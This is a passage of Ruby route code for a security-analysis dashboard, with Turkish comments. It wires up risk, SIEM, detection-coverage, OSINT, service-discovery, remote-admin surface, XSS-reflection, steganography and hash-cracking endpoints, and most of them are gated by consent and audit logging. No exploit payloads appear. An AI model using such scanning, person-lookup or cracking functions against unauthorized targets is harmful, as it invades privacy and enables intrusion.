      findings = if body['findings'].is_a?(Array)
                   body['findings']
                 else
                   STATE_MUTEX.synchronize do
                     out = []
                     (STATE[:vulnerabilities] || []).each do |v|
                       out << {
                         source: 'vuln_scan',
                         id: (v['id'] || v[:id] || v['cve_id'] || v[:cve_id]).to_s,
                         detail: (v['description'] || v[:description] || v.to_s).to_s[0, 240]
                       }
                     end
                     (STATE[:hosts] || {}).each do |ip, h|
                       ports = h.is_a?(Hash) ? (h['ports'] || h[:ports]) : nil
                       Array(ports).each do |p|
                         port = p.is_a?(Hash) ? (p['port'] || p[:port]) : p
                         out << { source: 'port_scan', id: "#{ip}:#{port}", detail: 'open port from real discovery' }
                       end
                     end
                     out
                   end
                 end
      begin
        NetworkAnalyzer::MitreEngine.map(findings).to_json
      rescue => e
        {
          status: 'error', reason: e.class.to_s, simulated: false,
          error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
        }.to_json
      end
    end

    # ==========================================
    # RISK / COMPLIANCE / REMEDIATION — GERÇEK BULGULAR + GERÇEK CVSS FEED
    # ==========================================

    get '/api/risk/status' do
      content_type :json
      NetworkAnalyzer::RiskEngine.tracker_status.to_json
    end

    post '/api/risk/analyze' do
      content_type :json
      begin
        body = JSON.parse(request.body.read) rescue {}
        findings = if body['findings'].is_a?(Array)
                     body['findings']
                   else
                     STATE_MUTEX.synchronize do
                       NetworkAnalyzer::FindingAggregator.snapshot(STATE)[:findings]
                     end
                   end
        NetworkAnalyzer::RiskEngine.analyze(findings).to_json
      rescue => e
        {
          status: 'error', reason: e.class.to_s, simulated: false,
          error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
        }.to_json
      end
    end

    get '/api/remediation' do
      content_type :json
      NetworkAnalyzer::RiskEngine.tracker_status.to_json
    end

    post '/api/remediation/update' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      known_ids = STATE_MUTEX.synchronize do
        NetworkAnalyzer::FindingAggregator.snapshot(STATE)[:findings].map { |f| f[:id].to_s }
      end
      operator = NetworkAnalyzer::DashboardServer.safe_text(body['operator'].to_s, 128)
      target = NetworkAnalyzer::DashboardServer.safe_text(body['target'].to_s, 128)
      target = 'local' if target.empty?

      result = NetworkAnalyzer::RiskEngine.update_remediation(
        id: body['id'], status: body['status'], note: body['note'],
        operator: operator, known_ids: known_ids
      )
      NetworkAnalyzer::AuthzScope.audit_action(
        action: result[:ok] ? 'remediation_updated' : 'remediation_update_denied',
        target: target,
        result: { id: result[:id], status: result[:status], reason: result[:reason] }.compact
      )
      result.to_json
    rescue => e
      {
        ok: false, status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
      }.to_json
    end

    # ==========================================
    # EXERCISE CONTROL / TIMELINE / SCORING / REFEREE
    # ==========================================

    get '/api/exercise/status' do
      content_type :json
      NetworkAnalyzer::ExerciseEngine.status.to_json
    end

    get '/api/exercise/scenarios' do
      content_type :json
      NetworkAnalyzer::ExerciseEngine.list_scenarios.to_json
    end

    get '/api/exercise/exercises' do
      content_type :json
      NetworkAnalyzer::ExerciseEngine.list_exercises.to_json
    end

    post '/api/exercise/scenario' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::ExerciseEngine.create_scenario(
        name: body['name'], description: body['description'],
        steps: body['steps'], operator: body['operator']
      ).to_json
    rescue => e
      { status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/exercise/start' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::ExerciseEngine.start_exercise(
        scenario_id: body['scenario_id'] || body['id'], operator: body['operator']
      ).to_json
    rescue => e
      { status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/exercise/timeline' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      snapshot = STATE_MUTEX.synchronize { STATE.dup }
      NetworkAnalyzer::ExerciseEngine.collect_timeline(
        exercise_id: body['exercise_id'] || body['id'], state: snapshot
      ).to_json
    rescue => e
      { status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/exercise/score' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::ExerciseEngine.score_exercise(
        exercise_id: body['exercise_id'] || body['id']
      ).to_json
    rescue => e
      { status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/exercise/referee' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::ExerciseEngine.referee_decision(
        exercise_id: body['exercise_id'] || body['id'], step_id: body['step_id'],
        observed: body['observed'], detection: body['detection'],
        note: body['note'], operator: body['operator']
      ).to_json
    rescue => e
      { status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/exercise/stop' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::ExerciseEngine.stop_exercise(
        exercise_id: body['exercise_id'] || body['id'], operator: body['operator'], aborted: false
      ).to_json
    rescue => e
      { status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/exercise/kill' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::ExerciseEngine.stop_exercise(
        exercise_id: body['exercise_id'] || body['id'], operator: body['operator'], aborted: true
      ).to_json
    rescue => e
      { status: 'error', reason: e.class.to_s, simulated: false,
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    # ==========================================
    # SIEM / SIGMA / FIM / CIS-ALIGNED LOCAL AUDIT
    # ==========================================

    get '/api/siem/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::SiemEngine)
        return { status: 'unavailable', reason: 'siem_engine_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::SiemEngine.status.to_json
    end

    post '/api/siem/logs/collect' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      result = NetworkAnalyzer::SiemEngine.collect_logs(
        source: body['source'], channel: body['channel'],
        limit: body['limit'] || 100, query: body['query']
      )
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'siem_log_collect', target: '127.0.0.1',
        result: { source: result[:source], collected: result[:collected], status: result[:status] }
      ) if result[:status] == 'completed'
      result.to_json
    end

    post '/api/siem/sigma/validate' do
      content_type :json
      NetworkAnalyzer::SiemEngine.sigma_validate.to_json
    end

    post '/api/siem/sigma/match' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      result = NetworkAnalyzer::SiemEngine.sigma_match(
        source: body['source'], channel: body['channel'], limit: body['limit'] || 200
      )
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'siem_sigma_match', target: '127.0.0.1',
        result: { status: result[:status], matched: result[:matched_count], events: result[:evaluated_events] }
      ) if result[:status] == 'completed'
      result.to_json
    end

    get '/api/siem/fim/status' do
      content_type :json
      NetworkAnalyzer::SiemEngine.fim_status.to_json
    end

    post '/api/siem/fim/baseline' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::SiemEngine.fim_baseline(paths: body['paths'] || body['path']).to_json
    end

    post '/api/siem/fim/check' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::SiemEngine.fim_check(paths: body['paths'] || body['path']).to_json
    end

    post '/api/siem/cis/audit' do
      content_type :json
      unless defined?(NetworkAnalyzer::ComplianceAudit)
        return { status: 'unavailable', reason: 'compliance_engine_unavailable', simulated: false }.to_json
      end
      body = JSON.parse(request.body.read) rescue {}
      profile = body['profile'].to_s.strip
      profile = 'auto' if profile.empty?
      profile = 'auto' unless NetworkAnalyzer::ComplianceAudit::PROFILES.any? { |p| p[:id] == profile }

      task_id = SecureRandom.hex(8)
      task = {
        'task_id' => task_id, 'status' => 'running', 'profile' => profile,
        'started_at' => Time.now.utc.iso8601, 'simulated' => false,
        'source' => 'local_readonly_os_command', 'target' => '127.0.0.1'
      }
      STATE_MUTEX.synchronize do
        STATE[:siem_tasks] ||= {}
        STATE[:siem_tasks][task_id] = task
      end
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'siem_cis_audit', target: '127.0.0.1', task_id: task_id, result: { profile: profile }
      )

      Thread.new do
        begin
          raw = NetworkAnalyzer::ComplianceAudit.run(target: '127.0.0.1', profile: profile, task_id: task_id)
          mapped = NetworkAnalyzer::SiemEngine.cis_result(raw)
          raw.each { |k, v| task[k.to_s] = v }
          task['mapped'] = mapped
          task['status'] = (raw['status'] || raw[:status] || 'completed').to_s
          task['end_at'] = Time.now.utc.iso8601
        rescue => e
          task['status'] = 'error'
          task['error'] = NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
          task['end_at'] = Time.now.utc.iso8601
        ensure
          STATE_MUTEX.synchronize do
            STATE[:siem_tasks] ||= {}
            STATE[:siem_tasks][task_id] = task
          end
        end
      end

      { task_id: task_id, status: 'started', profile: profile, simulated: false }.to_json
    end

    get '/api/siem/cis/status/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { (STATE[:siem_tasks] || {})[params[:task_id]] }
      task ? task.to_json : { status: 'error', reason: 'task_not_found', simulated: false }.to_json
    end

    # ==========================================
    # DETECTION COVERAGE / GAP / MTTD-MTTR
    # ==========================================

    get '/api/detection/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::DetectionCoverageEngine)
        return { status: 'unavailable', reason: 'detection_engine_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::DetectionCoverageEngine.status.to_json
    end

    get '/api/detection/cases' do
      content_type :json
      unless defined?(NetworkAnalyzer::DetectionCoverageEngine)
        return { status: 'unavailable', reason: 'detection_engine_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::DetectionCoverageEngine.cases.to_json
    end

    post '/api/detection/cases' do
      content_type :json
      unless defined?(NetworkAnalyzer::DetectionCoverageEngine)
        return { status: 'unavailable', reason: 'detection_engine_unavailable', simulated: false }.to_json
      end
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::DetectionCoverageEngine.add_case(body).to_json
    end

    post '/api/detection/sigma/ingest' do
      content_type :json
      unless defined?(NetworkAnalyzer::DetectionCoverageEngine) && defined?(NetworkAnalyzer::SiemEngine)
        return { status: 'unavailable', reason: 'detection_or_siem_engine_unavailable', simulated: false }.to_json
      end
      body = JSON.parse(request.body.read) rescue {}
      matched = NetworkAnalyzer::SiemEngine.sigma_match(
        source: body['source'], channel: body['channel'], limit: body['limit'] || 200
      )
      result = if matched[:status] == 'completed'
                 NetworkAnalyzer::DetectionCoverageEngine.ingest_sigma(matched)
               else
                 { status: matched[:status], reason: matched[:reason], simulated: false }
               end
      # Üst düzey durum alanı, sarmalayıcı yanıtın hata/erişilemezlik
      # durumunda kanıt havuzuna yazılmasını engeller.
      { status: result[:status] || matched[:status], sigma: matched, ingest: result }.to_json
    end

    post '/api/detection/exercise/ingest' do
      content_type :json
      unless defined?(NetworkAnalyzer::DetectionCoverageEngine)
        return { status: 'unavailable', reason: 'detection_engine_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::DetectionCoverageEngine.ingest_exercise.to_json
    end

    post '/api/detection/coverage' do
      content_type :json
      unless defined?(NetworkAnalyzer::DetectionCoverageEngine)
        return { status: 'unavailable', reason: 'detection_engine_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::DetectionCoverageEngine.coverage.to_json
    end

    post '/api/detection/metrics' do
      content_type :json
      unless defined?(NetworkAnalyzer::DetectionCoverageEngine)
        return { status: 'unavailable', reason: 'detection_engine_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::DetectionCoverageEngine.metrics.to_json
    end

    # ==========================================
    # SAST / DEPENDENCY AUDIT — GERÇEK ARAÇ ÇIKTILARI, FAIL-CLOSED
    # ==========================================

    get '/api/sast/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::SastAuditEngine)
        return { status: 'unavailable', reason: 'sast_engine_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::SastAuditEngine.status.to_json
    end

    post '/api/sast/scan' do
      content_type :json
      unless defined?(NetworkAnalyzer::SastAuditEngine)
        return { status: 'unavailable', reason: 'sast_engine_unavailable', simulated: false }.to_json
      end
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::SastAuditEngine.scan(body).to_json
    end

    # ==========================================
    # OSINT / EXPOSURE AUDIT — YALNIZCA KENDİ VARLIKLARIN
    # Üçüncü kişi IP/konum tespiti yok; hedef allowlist veya kendi genel IP.
    # ==========================================

    get '/api/osint/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        NetworkAnalyzer::OsintEngine.status.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/self-ip' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.self_ip(force: body['force'] == true).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/dns-resolver' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        NetworkAnalyzer::OsintEngine.dns_resolver.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/dns-inventory' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.dns_inventory(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/tls-certificate' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.tls_certificate(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/http-headers' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.http_security_headers(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/web-posture' do
      content_type :json
      unless defined?(NetworkAnalyzer::WebPosture)
        return { status: 'unavailable', reason: 'web_posture_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        raw_target = (body['target'] || body['url'] || body['host'] || body['domain']).to_s.strip
        return { status: 'error', reason: 'target_required', simulated: false }.to_json if raw_target.empty?

        host, _scheme, _port = NetworkAnalyzer::WebPosture.normalize_target(raw_target)
        return { status: 'error', reason: 'invalid_target', simulated: false }.to_json if host.nil?

        gate = { allowed: true }
        if defined?(NetworkAnalyzer::AuthzScope)
          allowed, info = NetworkAnalyzer::AuthzScope.authorized?(host, 'scan')
          unless allowed
            return { status: 'error', error: info.to_s, reason: info.to_s, target: host, simulated: false }.to_json
          end
          self_target = NetworkAnalyzer::AuthzScope.local_machine_target?(host) ||
                        NetworkAnalyzer::AuthzScope.local_network_target?(host)
          if !self_target && !explicit_consent?(body)
            return { status: 'error', error: 'consent_required', reason: 'consent_required', target: host,
                     detail: 'Yetkili üçüncü taraf hedef için consent=true ve authorized=true gerekir.', simulated: false }.to_json
          end
          gate = info.is_a?(Hash) ? info : {}
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'web_posture', target: host,
            result: { port: body['port'], path: body['path'] }
          )
        end

        result = NetworkAnalyzer::WebPosture.audit(
          raw_target,
          port: body['port'],
          path: (body['path'] || '/').to_s,
          timeout: (body['timeout'] || 8).to_i.clamp(2, 20)
        )
        result = result.merge(authz_basis: gate[:local_network_target] ? 'local_network' : gate[:local_machine_target] ? 'local_machine' : 'authorized_scope') if result.is_a?(Hash)
        result.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/ip-reputation' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.ip_reputation(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    get '/api/osint/leak-config' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        NetworkAnalyzer::OsintEngine.leak_config.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/dns-posture' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.dns_posture(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/dns-hygiene' do
      content_type :json
      unless defined?(NetworkAnalyzer::DnsHygiene)
        return { status: 'unavailable', reason: 'dns_hygiene_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        domain = body['domain'].to_s.strip
        return { status: 'error', error: 'domain_required', reason: 'domain_required', simulated: false }.to_json if domain.empty?

        if defined?(NetworkAnalyzer::AuthzScope)
          allowed, info = NetworkAnalyzer::AuthzScope.authorized?(domain, 'scan')
          unless allowed
            unless explicit_consent?(body)
              return { status: 'error', error: 'consent_required', reason: 'consent_required',
                       target: domain, detail: info.to_s, simulated: false }.to_json
            end
          end
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'dns_hygiene', target: domain,
            result: { timeout: body['timeout'] }
          )
        end

        result = NetworkAnalyzer::DnsHygiene.audit(
          domain,
          timeout: (body['timeout'] || 6).to_i.clamp(2, 15),
          dkim_selectors: body['dkim_selectors']
        )
        result.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    get '/api/discovery/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::ServiceDiscovery)
        return { status: 'unavailable', reason: 'service_discovery_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::ServiceDiscovery.status.to_json
    end

    post '/api/discovery/services' do
      content_type :json
      unless defined?(NetworkAnalyzer::ServiceDiscovery)
        return { status: 'unavailable', reason: 'service_discovery_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        target = body['target'].to_s.strip
        checks = Array(body['checks']).map(&:to_s) & NetworkAnalyzer::ServiceDiscovery::CHECKS
        checks = (target.empty? ? %w[mdns ssdp] : NetworkAnalyzer::ServiceDiscovery::CHECKS) if checks.empty?

        if target.empty? && (checks & %w[snmp smb]).any?
          return { status: 'error', error: 'target_required', reason: 'target_required', simulated: false }.to_json
        end

        if !target.empty? && defined?(NetworkAnalyzer::AuthzScope)
          allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target, 'scan')
          unless allowed
            unless explicit_consent?(body)
              return { status: 'error', error: 'consent_required', reason: 'consent_required',
                       target: target, detail: info.to_s, simulated: false }.to_json
            end
          end
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'service_discovery', target: target,
            result: { checks: checks, timeout: body['timeout'] }
          )
        end

        result = NetworkAnalyzer::ServiceDiscovery.discover(
          target: target.empty? ? nil : target,
          checks: checks,
          timeout: (body['timeout'] || 3).to_i,
          community: body['community']
        )
        result.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/mail-headers' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.mail_headers(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    get '/api/osint/client-view' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        headers = {
          'user-agent' => request.user_agent,
          'accept-language' => request.env['HTTP_ACCEPT_LANGUAGE'],
          'referer' => request.referer,
          'x-forwarded-for' => request.env['HTTP_X_FORWARDED_FOR'],
          'x-real-ip' => request.env['HTTP_X_REAL_IP'],
          'sec-ch-ua' => request.env['HTTP_SEC_CH_UA'],
          'dnt' => request.env['HTTP_DNT']
        }
        NetworkAnalyzer::OsintEngine.client_view(request.ip, headers).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/exposure' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.exposure(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    get '/api/osint/playbook' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        NetworkAnalyzer::OsintEngine.playbook.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/osint/audit' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintEngine)
        return { status: 'unavailable', reason: 'osint_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::OsintEngine.audit(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    # ---------------------------------------------------------------
    # OsintHunter (MIT) — Ruby uyarlaması.
    # Üçüncü taraf kaynaklar yalnızca consent=true && authorized=true ile
    # sorgulanır. Her çalıştırma AuthzScope denetim kaydına yazılır.
    # ---------------------------------------------------------------
    get '/api/osinthunter/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintHunter)
        return { status: 'unavailable', reason: 'osinthunter_unavailable', simulated: false }.to_json
      end
      begin
        NetworkAnalyzer::OsintHunter.status.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    get '/api/osinthunter/result/:id' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintHunter)
        return { status: 'unavailable', reason: 'osinthunter_unavailable', simulated: false }.to_json
      end
      result = NetworkAnalyzer::OsintHunter.fetch(params[:id])
      if result
        result.to_json
      else
        { status: 'not_found', id: params[:id], simulated: false }.to_json
      end
    end

    get '/api/osinthunter/recent' do
      content_type :json
      unless defined?(NetworkAnalyzer::OsintHunter)
        return { status: 'unavailable', reason: 'osinthunter_unavailable', simulated: false }.to_json
      end
      limit = params[:limit].to_i
      limit = 20 if limit <= 0
      { status: 'ok', results: NetworkAnalyzer::OsintHunter.recent([limit, 100].min) }.to_json
    end

    %w[username social domain ip email websearch person].each do |kind|
      post "/api/osinthunter/#{kind}" do
        content_type :json
        unless defined?(NetworkAnalyzer::OsintHunter)
          return { status: 'unavailable', reason: 'osinthunter_unavailable', simulated: false }.to_json
        end
        begin
          payload = json_body.merge('type' => kind)
          NetworkAnalyzer::OsintHunter.run(payload).to_json
        rescue => e
          { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
        end
      end
    end

    # ---------------------------------------------------------------
    # Sniffnet benzeri yerel trafik ozeti — salt okunur.
    # Harici istek yok; yalnizca isletim sistemi baglanti tablosu ve STATE.
    # ---------------------------------------------------------------
    get '/api/sniffnet/overview' do
      content_type :json
      unless defined?(NetworkAnalyzer::SniffnetLite)
        return { status: 'unavailable', reason: 'sniffnet_lite_unavailable', simulated: false }.to_json
      end
      begin
        now = Time.now.to_f
        cache = STATE_MUTEX.synchronize { STATE[:sniffnet_if_cache] }
        if cache && (now - cache[:at].to_f) < 20
          interfaces = cache[:data]
        else
          interfaces = NetworkAnalyzer::DashboardServer.list_interfaces rescue []
          STATE_MUTEX.synchronize { STATE[:sniffnet_if_cache] = { at: now, data: interfaces } }
        end

        snapshot = STATE_MUTEX.synchronize do
          {
            capturing: STATE[:capturing],
            capture_backend: STATE[:capture_backend],
            capture_interface: STATE[:capture_interface],
            capture_filter: STATE[:capture_filter],
            capture_started: STATE[:capture_started],
            capture_error: STATE[:capture_error],
            packets_total: STATE[:packets_total],
            captured_packets: Array(STATE[:captured_packets]).first(0),
            proto_stats: (STATE[:proto_stats] || {}).dup,
            bandwidth: { history: Array((STATE[:bandwidth] || {})[:history]).last(40) },
            interface: STATE[:interface],
            gateway: STATE[:gateway]
          }
        end
        result = NetworkAnalyzer::SniffnetLite.overview(snapshot, interfaces: interfaces)
        STATE_MUTEX.synchronize do
          STATE[:sniffnet_result] = result.merge('captured_at' => Time.now.iso8601)
        end
        result.to_json
      rescue => e
        { status: 'error', engine: 'sniffnet_lite_ruby', simulated: false,
          error: e.class.to_s, message: e.message.to_s[0, 200] }.to_json
      end
    end

    # ---------------------------------------------------------------
    # Remote Admin Attack — yalnizca yuzey/banner denetimi.
    # Brute-force, kimlik denemesi veya komut calistirma YOK.
    # ---------------------------------------------------------------
    post '/api/remoteadmin/scan' do
      content_type :json
      unless defined?(NetworkAnalyzer::AdminSurface)
        return { status: 'unavailable', reason: 'admin_surface_unavailable', simulated: false }.to_json
      end
      body = json_body
      target = safe_target(body['target'])
      return { error: 'invalid_target', simulated: false }.to_json unless target
      return consent_denied.to_json unless explicit_consent?(body)

      denied = scope_denied?(target, 'scan')
      return denied.to_json if denied

      result = NetworkAnalyzer::AdminSurface.scan(target, ports: body['ports'], timeout: [[body['timeout'].to_f, 0.5].max, 4.0].min)
      STATE_MUTEX.synchronize do
        STATE[:remoteadmin_results] ||= {}
        STATE[:remoteadmin_results][target] = result.merge(tested_at: Time.now.iso8601)
      end
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'remoteadmin_surface_scan', target: target,
        result: { open: result[:open_count], verdict: result[:verdict] }
      ) rescue nil
      result.to_json
    end

    get '/api/remoteadmin/results' do
      content_type :json
      results = STATE_MUTEX.synchronize { (STATE[:remoteadmin_results] || {}).dup }
      { status: 'ok', results: results, simulated: false }.to_json
    end

    # ---------------------------------------------------------------
    # XSS Attack — yalnizca zararsiz yansima testi.
    # Script calistirilmaz; form gonderilmez.
    # ---------------------------------------------------------------
    post '/api/xss/reflect' do
      content_type :json
      unless defined?(NetworkAnalyzer::XssReflect)
        return { status: 'unavailable', reason: 'xss_reflect_unavailable', simulated: false }.to_json
      end
      body = json_body
      url = body['url'].to_s.strip
      return { error: 'url_required', simulated: false }.to_json if url.empty?
      return consent_denied.to_json unless explicit_consent?(body)

      host = begin
        URI(url.match?(%r{\Ahttps?://}i) ? url : "http://#{url}").host.to_s
      rescue
        ''
      end
      return { error: 'invalid_url', simulated: false }.to_json if host.empty?

      denied = scope_denied?(host, 'vuln')
      return denied.to_json if denied

      result = NetworkAnalyzer::XssReflect.test(url, params: body['params'])
      STATE_MUTEX.synchronize do
        STATE[:xss_results] ||= []
        STATE[:xss_results] << result.merge('tested_at' => Time.now.iso8601)
        STATE[:xss_results].shift while STATE[:xss_results].length > 50
      end
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'xss_reflection_test', target: host,
        result: { verdict: result[:verdict], raw: result.dig(:summary, :reflected_raw) }
      ) rescue nil
      result.to_json
    end

    # ---------------------------------------------------------------
    # Steganography — yerel dosya analizi. Dosya disariya gitmez.
    # ---------------------------------------------------------------
    post '/api/stego/analyze' do
      content_type :json
      unless defined?(NetworkAnalyzer::Stego)
        return { status: 'unavailable', reason: 'stego_unavailable', simulated: false }.to_json
      end
      body = json_body
      result = NetworkAnalyzer::Stego.analyze(body['filename'], body['data'])
      STATE_MUTEX.synchronize do
        STATE[:stego_results] ||= []
        STATE[:stego_results] << result.merge('tested_at' => Time.now.iso8601)
        STATE[:stego_results].shift while STATE[:stego_results].length > 25
      end
      result.to_json
    end

    # ---------------------------------------------------------------
    # Hash Cracking — yalnizca yerel sozluk denemesi.
    # ---------------------------------------------------------------
    get '/api/hash/wordlists' do
      content_type :json
      unless defined?(NetworkAnalyzer::HashCracker)
